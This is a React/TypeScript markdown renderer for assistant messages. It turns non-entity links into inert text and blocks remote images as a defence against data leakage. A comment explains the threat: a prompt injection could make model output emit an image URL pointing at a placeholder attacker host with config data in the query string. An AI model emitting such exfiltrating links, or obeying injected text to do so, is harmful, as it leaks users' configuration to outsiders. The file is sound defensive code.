import ReactMarkdown, { defaultUrlTransform, type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { EntityLink } from "./EntityLink";
import { isEntityHref, parseEntityHref } from "./entityRefs";

/** Renderer overrides shared by every markdown bubble. Defined once at module
 *  scope so react-markdown doesn't see a new object identity every render. */
const components: Components = {
  // Wide tables would otherwise blow past the bubble's max-width; give them
  // their own horizontal scroller.
  table: ({ node: _node, ...props }) => (
    <div className="md-table-wrap">
      <table {...props} />
    </div>
  ),
  // `onops://` links are references to things on the canvas (see
  // entityRefs.ts) and become clickable chips. Anything else has nowhere safe
  // to go — there is no shell bridge in the preload, and navigating would
  // replace the app itself. Show the target, don't follow it.
  a: ({ node: _node, href, children }) => {
    const entity = parseEntityHref(href);
    if (entity) return <EntityLink entity={entity}>{children}</EntityLink>;
    // Not an <a> at all: with an href, a middle-click or a drag onto the
    // window would still navigate (preventDefault only covers left-click).
    return (
      <span className="md-link" title={href}>
        {children}
      </span>
    );
  },
  // Model output can carry text from devices, so a prompt injection could
  // make it emit ![](https://attacker/?d=<config>) — which a plain <img>
  // fetches on render, no click needed. Only inline data is shown; anything
  // remote is reduced to its alt text and address.
  img: ({ node: _node, src, alt }) => {
    if (typeof src === "string" && src.startsWith("data:image/")) {
      return <img src={src} alt={alt ?? ""} />;
    }
    return (
      <span className="md-link" title={typeof src === "string" ? src : undefined}>
        [image{alt ? `: ${alt}` : ""}]
      </span>
    );
  },
};

const plugins = [remarkGfm];

/** The default transform blanks out unknown schemes, which would strip our
 *  entity references before the `a` override ever sees them. */
const urlTransform = (url: string) =>
  isEntityHref(url) ? url : defaultUrlTransform(url);

/** Assistant prose rendered as markdown. Never emits raw HTML: react-markdown
 *  drops it unless rehype-raw is installed, which it deliberately is not. */
export function Markdown({ text }: { text: string }) {
  return (
    <div className="md">
      <ReactMarkdown
        remarkPlugins={plugins}
        components={components}
        urlTransform={urlTransform}
      >
        {text}
      </ReactMarkdown>
    </div>
  );
}
